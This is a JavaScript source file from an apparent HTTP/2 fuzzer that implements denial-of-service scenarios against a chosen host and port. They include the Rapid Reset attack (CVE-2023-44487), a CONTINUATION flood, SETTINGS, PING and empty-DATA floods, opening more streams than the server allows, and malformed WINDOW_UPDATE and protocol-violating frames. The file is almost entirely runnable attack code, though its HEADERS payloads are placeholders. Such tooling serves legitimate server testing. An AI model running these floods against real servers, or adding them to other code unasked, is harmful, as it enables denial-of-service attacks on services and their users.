// http2-fuzzer-core/lib/cve_scenarios.js
const HTTP2Client = require('./http2_client');
const { createFrameHeader, FrameType, Flag } = require('./frame_generator');
// For now, simple HEADERS and RST_STREAM. Full HPACK encoding will be needed for proper headers.
// This is a simplified representation for demonstration.

/**
 * Implements a simplified Rapid Reset Attack scenario (CVE-2023-44487).
 * Sends a large number of HEADERS frames followed by immediate RST_STREAM frames.
 * This version uses raw bytes for basic frames. A full HPACK encoder is needed for realistic HEADERS.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numResets - Number of rapid resets to perform.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function rapidResetAttack(host, port, numResets = 1000, tlsOptions = {}) {
    console.log(`[CVE] Initiating Rapid Reset Attack against ${host}:${port} with ${numResets} resets.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for Rapid Reset Attack.');
            return false;
        }

        // Send connection preface (empty SETTINGS frame)
        // A real HTTP/2 connection starts with a client connection preface
        // which is a SETTINGS frame.
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        let streamId = 1;
        for (let i = 0; i < numResets; i++) {
            // Simplified HEADERS frame (needs HPACK for real headers)
            // For a basic test, we'll just create a minimal HEADERS frame.
            // A real HEADERS frame payload would be HPACK-encoded.
            // Length: 4 (for stream dependency + weight) + some header data (placeholder)
            const headersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder for HPACK-encoded headers
            const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
            socket.write(Buffer.concat([headersFrame, headersPayload]));

            // RST_STREAM frame
            const rstStreamPayload = Buffer.alloc(4);
            rstStreamPayload.writeUInt32BE(0x08, 0); // PROTOCOL_ERROR (example error code)
            const rstStreamFrame = createFrameHeader(rstStreamPayload.length, FrameType.RST_STREAM, 0, streamId);
            socket.write(Buffer.concat([rstStreamFrame, rstStreamPayload]));

            streamId += 2; // Client-initiated streams must use odd-numbered stream IDs
            if (i % 100 === 0) {
                console.log(`Sent ${i + 1} resets...`);
            }
        }
        console.log(`[CVE] Rapid Reset Attack completed with ${numResets} resets.`);
        return true;

    } catch (error) {
        console.error(`[CVE] Rapid Reset Attack failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements a simplified CONTINUATION Flood scenario.
 * Sends a HEADERS frame followed by multiple CONTINUATION frames without the END_HEADERS flag.
 * This is a raw byte implementation. Full HPACK encoder is needed for realistic headers.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numContinuationFrames - Number of CONTINUATION frames to send.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function continuationFlood(host, port, numContinuationFrames = 100, tlsOptions = {}) {
    console.log(`[CVE] Initiating CONTINUATION Flood against ${host}:${port} with ${numContinuationFrames} CONTINUATION frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for CONTINUATION Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1; // Use stream 1 for this test

        // Simplified HEADERS frame (without END_HEADERS flag)
        const initialHeadersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
        const headersFrame = createFrameHeader(initialHeadersPayload.length, FrameType.HEADERS, 0, streamId); // No END_HEADERS
        socket.write(Buffer.concat([headersFrame, initialHeadersPayload]));

        // Send CONTINUATION frames without END_HEADERS flag
        const continuationPayload = Buffer.from([0x01, 0x02, 0x03, 0x04]); // Small arbitrary data
        for (let i = 0; i < numContinuationFrames; i++) {
            const flags = (i === numContinuationFrames - 1) ? Flag.END_HEADERS : 0; // Only last frame has END_HEADERS
            const continuationFrame = createFrameHeader(continuationPayload.length, FrameType.CONTINUATION, flags, streamId);
            socket.write(Buffer.concat([continuationFrame, continuationPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} CONTINUATION frames...`);
            }
        }
        console.log(`[CVE] CONTINUATION Flood completed with ${numContinuationFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[CVE] CONTINUATION Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements a SETTINGS Flood scenario.
 * Sends a large number of SETTINGS frames to the target.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numSettingsFrames - Number of SETTINGS frames to send.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function settingsFlood(host, port, numSettingsFrames = 100, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating SETTINGS Flood against ${host}:${port} with ${numSettingsFrames} frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for SETTINGS Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        // Send SETTINGS frames
        const settingsPayload = Buffer.from([]); // Empty payload
        for (let i = 0; i < numSettingsFrames; i++) {
            const settingsFrame = createFrameHeader(settingsPayload.length, FrameType.SETTINGS, 0, 0);
            socket.write(Buffer.concat([settingsFrame, settingsPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} SETTINGS frames...`);
            }
        }
        console.log(`[FUZZ] SETTINGS Flood completed with ${numSettingsFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] SETTINGS Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements a PING Flood scenario.
 * Sends a large number of PING frames to the target.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numPingFrames - Number of PING frames to send.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function pingFlood(host, port, numPingFrames = 100, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating PING Flood against ${host}:${port} with ${numPingFrames} frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for PING Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        // Send PING frames
        const pingPayload = Buffer.alloc(8); // PING frames have an 8-byte payload
        for (let i = 0; i < numPingFrames; i++) {
            const pingFrame = createFrameHeader(pingPayload.length, FrameType.PING, 0, 0);
            socket.write(Buffer.concat([pingFrame, pingPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} PING frames...`);
            }
        }
        console.log(`[FUZZ] PING Flood completed with ${numPingFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] PING Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements an Empty Frames Flood scenario.
 * Sends a large number of empty DATA frames to the target.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numEmptyFrames - Number of empty frames to send.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function emptyFramesFlood(host, port, numEmptyFrames = 100, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Empty Frames Flood against ${host}:${port} with ${numEmptyFrames} frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for Empty Frames Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1; // Use stream 1 for this test

        // Simplified HEADERS frame to open the stream
        const initialHeadersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
        const headersFrame = createFrameHeader(initialHeadersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame, initialHeadersPayload]));


        // Send empty DATA frames
        const emptyPayload = Buffer.from([]);
        for (let i = 0; i < numEmptyFrames; i++) {
            const flags = (i === numEmptyFrames - 1) ? Flag.END_STREAM : 0; // Only last frame has END_STREAM
            const dataFrame = createFrameHeader(emptyPayload.length, FrameType.DATA, flags, streamId);
            socket.write(Buffer.concat([dataFrame, emptyPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} empty DATA frames...`);
            }
        }
        console.log(`[FUZZ] Empty Frames Flood completed with ${numEmptyFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Empty Frames Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Attempts to open more streams than the server's advertised SETTINGS_MAX_CONCURRENT_STREAMS limit.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function ignoreMaxConcurrentStreams(host, port, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Ignore Max Concurrent Streams against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for Ignore Max Concurrent Streams.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        let maxStreams = 100; // Default value if not advertised by the server
        const serverSettings = await new Promise((resolve) => {
            socket.once('data', (data) => {
                // Super simplified parser for SETTINGS frame
                let offset = 0;
                while (offset < data.length) {
                    const length = data.readUIntBE(offset, 3);
                    const type = data.readUInt8(offset + 3);
                    if (type === FrameType.SETTINGS) {
                        const payload = data.slice(offset + 9, offset + 9 + length);
                        for (let i = 0; i < payload.length; i += 6) {
                            const id = payload.readUInt16BE(i);
                            if (id === 0x3) { // SETTINGS_MAX_CONCURRENT_STREAMS
                                maxStreams = payload.readUInt32BE(i + 2);
                                console.log(`[FUZZ] Server advertised SETTINGS_MAX_CONCURRENT_STREAMS: ${maxStreams}`);
                                resolve(true);
                                return;
                            }
                        }
                    }
                    offset += 9 + length;
                }
                resolve(false);
            });
        });

        if (!serverSettings) {
            console.log('[FUZZ] Could not determine SETTINGS_MAX_CONCURRENT_STREAMS, using default of 100.');
        }

        const streamsToOpen = maxStreams + 10; // Try to open 10 more streams than the limit
        console.log(`[FUZZ] Attempting to open ${streamsToOpen} streams...`);

        let streamId = 1;
        for (let i = 0; i < streamsToOpen; i++) {
            const headersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
            const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
            socket.write(Buffer.concat([headersFrame, headersPayload]));
            streamId += 2;
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} HEADERS frames...`);
            }
        }

        console.log(`[FUZZ] Ignore Max Concurrent Streams completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Ignore Max Concurrent Streams failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends erratic WINDOW_UPDATE frames.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function erraticWindowUpdate(host, port, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Erratic WINDOW_UPDATE against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for Erratic WINDOW_UPDATE.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1;

        // Open a stream
        const headersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
        const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame, headersPayload]));

        // 1. Send WINDOW_UPDATE with 0 increment
        console.log('[FUZZ] Sending WINDOW_UPDATE with 0 increment...');
        const windowUpdatePayload_Zero = Buffer.alloc(4);
        windowUpdatePayload_Zero.writeUInt32BE(0, 0);
        const windowUpdateFrame_Zero = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, streamId);
        socket.write(Buffer.concat([windowUpdateFrame_Zero, windowUpdatePayload_Zero]));

        // 2. Send WINDOW_UPDATE for a closed stream
        console.log('[FUZZ] Sending WINDOW_UPDATE for a closed stream...');
        const rstStreamPayload = Buffer.alloc(4);
        rstStreamPayload.writeUInt32BE(0x08, 0); // PROTOCOL_ERROR
        const rstStreamFrame = createFrameHeader(rstStreamPayload.length, FrameType.RST_STREAM, 0, streamId);
        socket.write(Buffer.concat([rstStreamFrame, rstStreamPayload]));

        const windowUpdatePayload_Closed = Buffer.alloc(4);
        windowUpdatePayload_Closed.writeUInt32BE(100, 0);
        const windowUpdateFrame_Closed = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, streamId);
        socket.write(Buffer.concat([windowUpdateFrame_Closed, windowUpdatePayload_Closed]));


        // 3. Send WINDOW_UPDATE with stream ID 0
        console.log('[FUZZ] Sending WINDOW_UPDATE with stream ID 0...');
        const windowUpdatePayload_Stream0 = Buffer.alloc(4);
        windowUpdatePayload_Stream0.writeUInt32BE(100, 0);
        const windowUpdateFrame_Stream0 = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, 0);
        socket.write(Buffer.concat([windowUpdateFrame_Stream0, windowUpdatePayload_Stream0]));

        // 4. Send WINDOW_UPDATE with a large increment
        console.log('[FUZZ] Sending WINDOW_UPDATE with a large increment...');
        const windowUpdatePayload_Large = Buffer.alloc(4);
        windowUpdatePayload_Large.writeUInt32BE(0x7FFFFFFF, 0); // Max possible value
        const windowUpdateFrame_Large = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, streamId + 2); // New stream
        socket.write(Buffer.concat([windowUpdateFrame_Large, windowUpdatePayload_Large]));


        console.log(`[FUZZ] Erratic WINDOW_UPDATE completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Erratic WINDOW_UPDATE failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends various frames that violate the HTTP/2 protocol.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function protocolViolation(host, port, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Protocol Violation against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw TLS socket for Protocol Violation.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        // 1. Send SETTINGS frame with non-zero stream ID
        console.log('[FUZZ] Sending SETTINGS frame with non-zero stream ID...');
        const settingsFrame_nonZeroStreamId = createFrameHeader(0, FrameType.SETTINGS, 0, 1);
        socket.write(settingsFrame_nonZeroStreamId);

        // 2. Send HEADERS frame with stream ID 0
        console.log('[FUZZ] Sending HEADERS frame with stream ID 0...');
        const headersPayload_stream0 = Buffer.from([]);
        const headersFrame_stream0 = createFrameHeader(headersPayload_stream0.length, FrameType.HEADERS, Flag.END_HEADERS, 0);
        socket.write(Buffer.concat([headersFrame_stream0, headersPayload_stream0]));

        // 3. Send CONTINUATION frame without preceding HEADERS
        console.log('[FUZZ] Sending CONTINUATION frame without preceding HEADERS...');
        const continuationPayload = Buffer.from([0x01, 0x02, 0x03, 0x04]);
        const continuationFrame_noHeaders = createFrameHeader(continuationPayload.length, FrameType.CONTINUATION, Flag.END_HEADERS, 3);
        socket.write(Buffer.concat([continuationFrame_noHeaders, continuationPayload]));

        // 4. Send a frame with an undefined type
        console.log('[FUZZ] Sending a frame with an undefined type...');
        const undefinedFrame = createFrameHeader(0, 0xFF, 0, 3);
        socket.write(undefinedFrame);

        // 5. Send DATA frame on an idle stream
        console.log('[FUZZ] Sending DATA frame on an idle stream...');
        const dataPayload = Buffer.from('hello');
        const dataFrame_idleStream = createFrameHeader(dataPayload.length, FrameType.DATA, 0, 5);
        socket.write(Buffer.concat([dataFrame_idleStream, dataPayload]));


        console.log(`[FUZZ] Protocol Violation completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Protocol Violation failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}


module.exports = {
    rapidResetAttack,
    continuationFlood,
    settingsFlood,
    pingFlood,
    emptyFramesFlood,
    ignoreMaxConcurrentStreams,
    erraticWindowUpdate,
    protocolViolation,
    // Add other CVE scenarios here
};
